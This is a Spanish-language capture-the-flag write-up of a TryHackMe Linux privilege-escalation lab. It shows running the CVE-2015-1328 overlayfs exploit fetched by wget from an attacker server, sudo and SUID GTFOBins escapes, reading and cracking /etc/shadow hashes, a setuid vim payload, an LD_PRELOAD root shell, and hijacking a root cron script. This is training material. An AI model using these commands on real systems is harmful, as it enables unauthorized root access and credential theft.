# Linux Privilege Escalation - TryHackMe

Sala de TryHackMe. IP: `10.67.175.6` — usuario `karen` / `Password1`. Hostname: `wade7363`.
Objetivo: escalar de usuario normal a **root** explotando un kernel antiguo. Flag obtenido: `THM-28392872729920`.

## 0. Conectividad — VPN caída (problema inicial)

La máquina no respondía (ping 100% loss y timeout en el puerto 22). Causa: la **VPN de TryHackMe estaba apagada** desde el 28-nov. Solución:

```bash
# En Kali:
sudo openvpn --config us-east-1-emoyada-premium.ovpn --daemon --log /tmp/openvpn.log

# Si la ruta 10.64.0.0/12 desaparece (dos instancias de OpenVPN con el mismo .ovpn
# se borran la ruta al cerrarse una):
sudo ip route add 10.64.0.0/12 via 192.168.128.1 dev tun1 metric 200
```

Verificación: `nc -zv 10.67.175.6 22` → `open`. La IP de Kali por la VPN queda en `192.168.131.171` (tun1).

**Lección:** en THM, si la máquina no responde, revisar la VPN antes que nada. Dejar una sola instancia de OpenVPN corriendo.

## 1. Reconocimiento de puertos

Solo un puerto abierto:

```bash
nmap -sV -T4 --top-ports 100 10.67.175.6
nmap -p- -T4 --min-rate 1000 10.67.175.6
sudo nmap -O --osscan-guess 10.67.175.6
```

- **22/tcp** → OpenSSH `6.6.1p1 Ubuntu 2ubuntu2.13` → indica **Ubuntu 14.04**
- Detección de SO: Linux kernel **3.8 – 3.16** (96%)

Sin web ni otros servicios: la vía de entrada es SSH con las credenciales de la sala.

## 2. Identificación del kernel (`uname -a`)

```bash
ssh karen@10.67.175.6
$ uname -a
Linux wade7363 3.13.0-24-generic #46-Ubuntu SMP Thu Apr 10 19:11:08 UTC 2014 x86_64 x86_64 x86_64 GNU/Linux
```

- Ubuntu 14.04 Trusty, kernel de **abril 2014** → sin parches desde entonces.
- `gcc 4.8.2` presente en el objetivo (se compila ahí, no en Kali).
- El sysctl `kernel.unprivileged_userns_clone` **no existe** → user namespaces habilitados por defecto (requisito del exploit de overlayfs ✓).
- `python 2.7.6` y `python3` disponibles.

## 3. Búsqueda de exploit compatible

```bash
searchsploit linux kernel 3.13 ubuntu
```

Resultado exacto para el kernel:

- **EDB-37292** (`ofs.c`) — *"Linux Kernel 3.13.0 < 3.19 (Ubuntu 12.04/14.04/14.10/15.04) - overlayfs Local Privilege Escalation"* → **CVE-2015-1328**, `Verified: True`
- Complemento: **EDB-37293.txt** (advisory técnico de la misma CVE).

## 4. Revisión del exploit ANTES de ejecutar

```bash
searchsploit -x 37292 --disable-colour
```

Revisión hecha sobre el código:

- **Mecanismo**: en un user-namespace monta overlayfs y abusa de que `ovl_copy_up_*` no verifica permisos de escritura en el upperdir → crea `/etc/ld.so.preload` como root → escribe dentro `/tmp/ofs-lib.so` (librería hook de `getuid`) → ejecuta `/bin/su`; al arrancar `su` (euid=0) la librería se autodespliega: borra `/etc/ld.so.preload` y `/tmp/ofs-lib.so` y lanza `sh -i` como root.
- **Requisitos**: `gcc` ✓, user namespaces ✓, kernel anterior al patch del 15-jun-2015 ✓ (nuestro es de 2014).
- **Efectos secundarios**: crea `/etc/ld.so.preload` (se autolimpia; si gcc falla queda vacío = inofensivo), `/tmp/ofs-lib.c`, `/tmp/ofs-lib.so`, `/tmp/ns_sploit` (todo se borra). Sin corrupción de memoria → **riesgo de panic bajo**.

## 5. Transferencia por servidor HTTP + wget

```bash
# Kali:
mkdir -p /tmp/opencode/www
cp /usr/share/exploitdb/exploits/linux/local/37292.c /tmp/opencode/www/
cd /tmp/opencode/www && python3 -m http.server 8888
# (el puerto 8000 puede estar ocupado → "Address already in use"; usar otro)

# Objetivo (vía SSH como karen):
cd /tmp && wget http://192.168.131.171:8888/37292.c
```

## 6. Compilar y ejecutar (en el objetivo)

```bash
cd /tmp && gcc 37292.c -o ofs -w
./ofs
```

Salida:

```
spawning threads
mount #1
mount #2
child threads done
/etc/ld.so.preload created
creating shared library
# id
uid=0(root) gid=0(root) groups=0(root),1001(karen)
```

**Nota:** compilar en el objetivo evita incompatibilidades de glibc (Kali tiene glibc nuevo; Ubuntu 14.04 tiene 2.19).

## 7. Flag y verificación de limpieza

```bash
# cat /home/matt/flag1.txt
THM-28392872729920
```

Post-explotación verificado:

- `/etc/ld.so.preload`, `/tmp/ofs-lib.so`, `/tmp/ofs-lib.c`, `/tmp/ns_sploit` → **todos eliminados** (autolimpieza del exploit) ✓
- Sin archivos SUID nuevos creados ✓
- Servidor HTTP local apagado tras la transferencia ✓

## 8. Enumeración post-root (hallazgos)

- `/root`: solo `.bashrc` y `.profile` — sin flag ahí.
- **Único flag en todo el sistema**: `/home/matt/flag1.txt` (root-owned, `-rwx------`). Escaneos públicos de la sala mencionan flags 2–6 (sudo con `find`/GTFOBins, SUID `base64`, capabilities `vim`, cron `backup.sh`, PATH hijack en `/home/murdoch`) pero **no existen en esta instancia** — verificar siempre en disco con `find / -name 'flag*' -type f`.
- SUID: solo la lista estándar de Ubuntu (sudo, su, mount, passwd, pkexec, ssh-keysign…) — nada personalizado.
- Capabilities: solo `cap_net_raw` (ping, arping) y `cap_ipc_lock` (gnome-keyring-daemon).
- Cron: únicamente jobs estándar de Ubuntu (anacron, apt, logrotate…).
- `/etc/sudoers`: sin reglas visibles para karen; `sudo -l` no se pudo confirmar (la sesión sin TTY da `no tty present` y luego el host dejó de aceptar conexiones).
- Solo hay dos usuarios con shell: `karen` (uid 1001, **sin directorio home**) y `matt` (`/home/matt`, con `flag1.txt`).

## 9. Parte 2 de la sala — abuso de sudo (GTFOBins)

La máquina se reinició con IP nueva: **`10.67.132.94`** (mismas credenciales `karen` / `Password1`).

### P1 — ¿Cuántos programas puede karen ejecutar con sudo?

```bash
ssh karen@10.67.132.94
sudo -l
```

```
User karen may run the following commands on ip-10-67-132-94:
    (ALL) NOPASSWD: /usr/bin/find
    (ALL) NOPASSWD: /usr/bin/less
    (ALL) NOPASSWD: /usr/bin/nano
```

**Respuesta: 3 programas** (`find`, `less`, `nano`).

### P2 — Contenido de flag2.txt

```bash
# Localizar (find corre como root con sudo):
sudo find / -name "flag2.txt" -type f 2>/dev/null
# → /home/ubuntu/flag2.txt

# Leerlo (patrón GTFOBins: -exec hereda los privilegios de find):
sudo find /home/ubuntu -name flag2.txt -exec cat {} \;
```

**Respuesta: `THM-402028394`**

### P3 — Shell root con Nmap bajo sudo (respuesta teórica, en inglés)

```
sudo nmap --interactive
```

Dentro de la consola interactiva de nmap: `!sh` (el prefijo `!` ejecuta comandos del sistema; con sudo activo → shell root). **Ojo:** THM exige respuestas en inglés sin traducir (el traductor del navegador las arruina).

### P4 — Hash de la contraseña de frank

`/etc/shadow` solo lo lee root; `cat` no está en sudoers, pero `find` sí, así que se usa como lanzador:

```bash
sudo find /etc -maxdepth 1 -name shadow -exec grep "^frank" {} \;
```

**Respuesta:**
```
$6$2.sUUDsOLIpXKxcr$eImtgFExyr2ls4jsghdD3DHLHHP9X50Iv.jNmwo/BJpphrPRJWjelWEz2HH.joV14aDEwW1c3CahzB1uaqeLR1
```

Formato: `$6$` = SHA-512 crypt → `$2.sUUDsOLIpXKxcr$` = salt → resto = hash. Crackeo opcional:
```bash
echo '$6$2.sUUDsOLIpXKxcr$...' > frank.hash
john --wordlist=/usr/share/wordlists/rockyou.txt frank.hash
```

### Vectores extra que enseña la sala (no hicieron falta aquí)

- **apache2 -f**: `sudo apache2 -f /etc/shadow` filtra la 1ª línea del archivo en el mensaje de error.
- **LD_PRELOAD (env_keep)**: si `sudo -l` mostrara `env_keep+=LD_PRELOAD`, compilar `gcc -fPIC -shared -o shell.so shell.c -nostartfiles` con un `_init()` que hace `setuid(0); system("/bin/bash")` y lanzar `sudo LD_PRELOAD=./shell.so find` → shell root.

## 10. Parte 3 de la sala — SUID (nano y base64)

IP nueva: **`10.65.176.106`** (la sala indicaba "1065.176.106" — faltaban puntos).

Enumeración inicial:

```bash
find / -type f -perm -04000 -ls 2>/dev/null   # binarios SUID
grep -E "/bin/(ba)?sh$" /etc/passwd           # usuarios con shell
```

- Usuarios con shell: `root`, `ubuntu`, **`gerryconway`**, **`user2`**, `karen`
- SUID interesante (además de `nano`): **`/usr/bin/base64`** (root)
- Flag: `/home/ubuntu/flag3.txt` (`-rwx------ root` → `cat` da Permission denied)

### P1 — Usuario con nombre de gran escritor de cómics

**Respuesta: `gerryconway`** (Gerry Conway, guionista de Marvel/DC — creador de The Punisher y co-creador de Wolverine).

### P2 — Contraseña de user2

```bash
echo Password1 | su - user2 -c "id"
# → uid=1002(user2) ✓ (LOGIN_OK)
```

**Respuesta: `Password1`** (misma que karen — reutilización de contraseña).
Alternativa didáctica: leer `/etc/shadow` con el `base64` SUID (`base64 /etc/shadow`), sacar el hash de user2 y crackearlo con `john --wordlist=rockyou.txt`.

### P3 — Contenido de flag3.txt

`cat` no puede leerlo (root-only), pero **`base64` tiene SUID** → corre como root y lee cualquier archivo:

```bash
base64 /home/ubuntu/flag3.txt
# → VEhNLTM4NDc4MzQK
echo VEhNLTM4NDc4MzQK | base64 -d
# → THM-3847834
```

**Respuesta: `THM-3847834`**

### Lección de la sección

SUID = el binario se ejecuta con privilegios de su **owner** (root). Un binario inofensivo como `base64` o `nano` en SUID permite **leer/escribir cualquier archivo como root** (GTFOBins: filtrar por `suid`).

## 11. Parte 4 de la sala — Linux capabilities

IP: **`10.64.129.141`**. Enumeración de capacidades (sin SUID — `getcap`):

```bash
getcap -r / 2>/dev/null
```

Resultado — **6 binarios** con capacidades:

| Binario | Capacidad |
|---|---|
| `/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper` | `cap_net_bind_service,cap_net_admin+ep` |
| `/usr/bin/traceroute6.iputils` | `cap_net_raw+ep` |
| `/usr/bin/mtr-packet` | `cap_net_raw+ep` |
| `/usr/bin/ping` | `cap_net_raw+ep` |
| `/home/karen/vim` | `cap_setuid+ep` ← explotable (lo menciona la sala) |
| `/home/ubuntu/view` | `cap_setuid+ep` ← **la respuesta de P2** |

### P1 — ¿Cuántos binarios tienen capacidades? → **6**

### P2 — ¿Qué otro binario se puede usar? → **`view`**

`view` (vim en modo solo-lectura) también tiene `cap_setuid+ep`, igual que `vim`.

### P3 — Contenido de flag4.txt → **`THM-9349843`**

```bash
ls -la /home/ubuntu/flag4.txt   # -rw-r--r-- root root → legible por todos
cat /home/ubuntu/flag4.txt      # → THM-9349843
```

El flag era world-readable: no hizo falta explotar nada. Payload documentado por si acaso (este `vim 8.1` **no tiene python** → error `E319: Sorry, the command is not available in this version`):

```bash
/home/karen/vim -c ':py import os; os.setuid(0); os.system("cat /home/ubuntu/flag4.txt")'
# Con vim compilado +python, esto da shell root (GTFOBins "vim")
```

## 12. Parte 5 de la sala — Cron (script modificable)

IP: **`10.66.140.247`**.

### P1 — ¿Cuántas tareas cron definidas por el usuario? → **4**

```bash
cat /etc/crontab
```

Además de las estándar de Ubuntu (anacron, run-parts...), hay 4 entradas personalizadas, todas `* * * * * root` (cada minuto):

```
* * * * *  root /antivirus.sh
* * * * *  root antivirus.sh          ← sin ruta absoluta (usa PATH)
* * * * *  root /home/karen/backup.sh  ← escribible por karen ✓
* * * * *  root /tmp/test.py
```

### P2 — Contenido de flag5.txt → **`THM-383000283`**

`backup.sh` es de karen y cron lo ejecuta **como root cada minuto** → se sobrescribe con payload:

```bash
printf '#!/bin/bash\ncp /home/ubuntu/flag5.txt /tmp/f5.out\nchmod 644 /tmp/f5.out\ngrep "^matt" /etc/shadow > /tmp/matt.hash\nchmod 644 /tmp/matt.hash\n' > /home/karen/backup.sh
chmod +x /home/karen/backup.sh   # OJO: sin +x cron NO lo ejecuta (sh -c lo necesita)
sleep 70                         # esperar al siguiente minuto
cat /tmp/f5.out                  # → THM-383000283
```

Nota: la primera vez falló por el bit de ejecución; la segunda corrió a los ~70 s.

### P3 — Contraseña de matt → **`123456`**

Del mismo payload, `/tmp/matt.hash`:

```
matt:$6$WHmIjebL7MA7KN9A$C4UBJB4WVI37r.Ct3Hbhd3YOcua3AUowO2w2RUNauW8IigHAyVlHzhLrIUxVSGa.twjHc71MoBJfjCTxrkiLR:...
```

```bash
echo 'matt:$6$WHmIjebL...' > matt.hash
john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt matt.hash
# → 123456 (1280 intentos, instantáneo)
```

**Respuesta: `123456`**

### Vector alternativo (no hizo falta)

- **PATH hijack**: la línea `root antivirus.sh` (sin ruta) busca el script en los directorios del PATH de crontab → crear `~/antivirus.sh` (o `./antivirus.sh` si PATH incluye `.`) y cron lo lanza como root.
- **Script borrado pero cron vivo**: si `/antivirus.sh` no existe, recrearlo en una ruta del PATH.

## Lecciones aprendidas

1. **VPN primero**: si THM no responde, comprobar OpenVPN y las rutas `10.64.0.0/12` antes de concluir que la máquina está caída.
2. **Banner → distro → kernel**: el banner de OpenSSH (`6.6.1p1 Ubuntu`) acota Ubuntu 14.04; `uname -a` da el kernel exacto; `searchsploit` con ambos devuelve un solo exploit.
3. **Leer el exploit antes de correrlo**: requisitos, mecanismo y efectos secundarios confirmados antes de transferirlo.
4. **HTTP + wget** para transferir (método de la sala): servidor en Kali por la IP de la VPN, `wget` desde la víctima.
5. **Compilar en el objetivo** siempre que haya gcc: evita problemas de glibc.
6. Los writeups públicos no siempre coinciden con tu instancia: confirmar los flags con `find` en la máquina.
7. **`sudo -l` siempre primero**: es la enumeración nº1 de privesc — de ahí salen los binarios con `NOPASSWD` (aquí: `find`, `less`, `nano`).
8. **GTFOBins**: cualquier binario autorizado con sudo/SUID/capacidad puede virarse — `find -exec cat` para leer archivos, `find -exec /bin/sh` para shell, `nmap --interactive` → `!sh`.
9. **Reutilización de contraseñas**: probar la misma password con `echo pass | su - usuario -c "id"` (aquí `Password1` sirvió para karen y user2).
10. **SUID ≠ capabilities**: un binario con `cap_setuid+ep` no aparece en `find -perm -04000`; enumerar ambos (`find -perm` + `getcap -r /`).
11. **Probar `cat` antes de explotar**: si el flag es `-rw-r--r--` se lee directo (flag4) — no asumir que hay que escalar.
12. **THM exige respuestas en inglés**: desactivar el traductor del navegador antes de contestar.
13. Las IPs de THM cambian al reiniciar la sala: siempre verificar con `nc -zv <IP> 22` antes de trabajar.
